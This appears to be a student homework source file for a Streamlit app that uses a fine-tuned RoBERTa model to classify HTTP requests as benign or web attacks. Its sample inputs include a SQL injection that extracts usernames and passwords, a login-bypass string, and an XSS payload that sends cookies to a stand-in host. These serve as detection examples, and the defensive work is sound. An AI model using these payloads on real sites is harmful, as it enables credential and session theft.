"""ISOM5160 Homework 3 - Web-Attack Detection Streamlit Application.

Loads a fine-tuned RoBERTa sequence-classification model from the
Hugging Face Hub and classifies HTTP requests or log entries as
Benign or Payload (web attack) with human-readable confidence scores.
"""

import os
from typing import Dict, Optional, Tuple

import streamlit as st
from transformers import Pipeline, pipeline

# Module-level constants
PATCH_VERSION = "Patch v1"
STUDENT_ID = "06180034"
MODEL_ID = "dan204689/isom5160-hw3-web-attack"
MAX_INPUT_CHARS = 2000

LABEL_INFO: Dict[str, Dict[str, str]] = {
    "Benign": {
        "title": "Benign (Normal Web Request)",
        "advice": "No attack pattern detected. Safe for normal handling.",
    },
    "Payload": {
        "title": "Payload (Potential Web Attack)",
        "advice": "Suspicious attack pattern detected. Flag for security review.",
    },
}

SAMPLE_INPUTS: Dict[str, str] = {
    "Select an example (optional)...": "",
    "Example 1: SQL Injection Attack (Payload)": (
        "GET /search.php?id=1' OR '1'='1' UNION SELECT username,password "
        "FROM users-- HTTP/1.1"
    ),
    "Example 2: XSS Script Attack (Payload)": (
        "POST /comment HTTP/1.1 | body=<script>document.location="
        "'http://evil.example/steal?c='+document.cookie</script>"
    ),
    "Example 3: Normal Web Request (Benign)": (
        "GET /courses/isom5160/syllabus.pdf HTTP/1.1 | "
        "User-Agent: Mozilla/5.0 | Accept: application/pdf"
    ),
}


def get_hf_token() -> Optional[str]:
    """Retrieve Hugging Face token from environment or Streamlit secrets.

    Returns:
        The HF_TOKEN string if configured, otherwise None.
    """
    env_token = os.getenv("HF_TOKEN")
    if env_token:
        return env_token
    try:
        secret_token = st.secrets.get("HF_TOKEN")
        if secret_token:
            return str(secret_token)
    except Exception:
        return None
    return None


@st.cache_resource
def load_classifier(model_id: str) -> Pipeline:
    """Load the fine-tuned text-classification pipeline on CPU.

    Args:
        model_id: Hugging Face Hub repository identifier.

    Returns:
        Initialized Hugging Face text-classification pipeline.
    """
    hf_token = get_hf_token()
    return pipeline(
        task="text-classification",
        model=model_id,
        device="cpu",
        token=hf_token,
        model_kwargs={"low_cpu_mem_usage": False},
    )


def prepare_input(raw_text: str, max_chars: int) -> Tuple[str, bool]:
    """Strip whitespace and truncate overly long input safely.

    Args:
        raw_text: Raw text entered by the user.
        max_chars: Maximum allowed character length.

    Returns:
        Tuple of (cleaned_text, was_truncated).
    """
    cleaned = raw_text.strip()
    if len(cleaned) > max_chars:
        return cleaned[:max_chars], True
    return cleaned, False


def classify_text(
    classifier: Pipeline,
    text: str,
) -> Dict[str, object]:
    """Run inference and format the prediction for human readers.

    Args:
        classifier: Loaded Hugging Face text-classification pipeline.
        text: Validated request or log string to classify.

    Returns:
        Dictionary with raw_label, title, advice, and confidence_pct.
    """
    outputs = classifier(text, truncation=True, max_length=256)
    top_pred = outputs[0]
    raw_label = str(top_pred.get("label", "Unknown"))
    score = float(top_pred.get("score", 0.0))
    confidence_pct = round(score * 100.0, 2)

    meta = LABEL_INFO.get(
        raw_label,
        {
            "title": raw_label,
            "advice": "Review the request log manually.",
        },
    )
    return {
        "raw_label": raw_label,
        "title": meta["title"],
        "advice": meta["advice"],
        "confidence_pct": confidence_pct,
    }


def display_result(result: Dict[str, object], analyzed_text: str) -> None:
    """Render classification results clearly in the Streamlit interface.

    Args:
        result: Formatted prediction dictionary from classify_text.
        analyzed_text: The cleaned request text that was evaluated.
    """
    raw_label = str(result["raw_label"])
    title = str(result["title"])
    advice = str(result["advice"])
    confidence_pct = float(result["confidence_pct"])

    st.subheader("Classification Result")
    if raw_label == "Payload":
        st.error(f"Prediction: **{title}** | Confidence: **{confidence_pct:.2f}%**")
    else:
        st.success(f"Prediction: **{title}** | Confidence: **{confidence_pct:.2f}%**")

    st.write(f"**Actionable Guidance:** {advice}")
    preview = analyzed_text if len(analyzed_text) <= 220 else analyzed_text[:220] + "..."
    st.code(preview, language="text")


def main() -> None:
    """Run the ISOM5160 Homework 3 Web-Attack Detection Streamlit app."""
    print(f"ISOM5160 Homework 3 Web-Attack Detector | {PATCH_VERSION}")

    st.set_page_config(
        page_title="ISOM5160 Web-Attack Detector",
        page_icon="🛡️",
        layout="centered",
    )

    st.title("🛡️ Web-Attack Detection Triage")
    st.markdown(f"**Student ID:** `{STUDENT_ID}` | **Version:** `{PATCH_VERSION}`")
    st.caption(f"Fine-tuned model: `{MODEL_ID}`")

    st.warning(
        "Notice: This application is a teaching prototype built for ISOM5160 "
        "and is not a production security control."
    )

    sample_choice = st.selectbox(
        "Load a sample HTTP request or log entry:",
        options=list(SAMPLE_INPUTS.keys()),
    )
    default_text = SAMPLE_INPUTS[sample_choice]

    user_input = st.text_area(
        "Paste HTTP request line, query string, URL path, or server log:",
        value=default_text,
        height=150,
        placeholder="e.g., GET /login.php?user=admin' OR 1=1-- HTTP/1.1",
    )

    if st.button("Classify Request", type="primary"):
        cleaned_text, was_truncated = prepare_input(user_input, MAX_INPUT_CHARS)
        if not cleaned_text:
            st.info("Please enter a non-empty HTTP request or log string before classifying.")
            return

        if was_truncated:
            st.warning(
                f"Input exceeded {MAX_INPUT_CHARS} characters and was truncated safely."
            )

        try:
            with st.spinner("Loading fine-tuned model and analysing request..."):
                clf = load_classifier(MODEL_ID)
                prediction = classify_text(clf, cleaned_text)
            display_result(prediction, cleaned_text)
        except Exception as exc:
            st.error(
                "Unable to classify request due to a model-loading or runtime error. "
                f"Details: {exc}"
            )


if __name__ == "__main__":
    main()
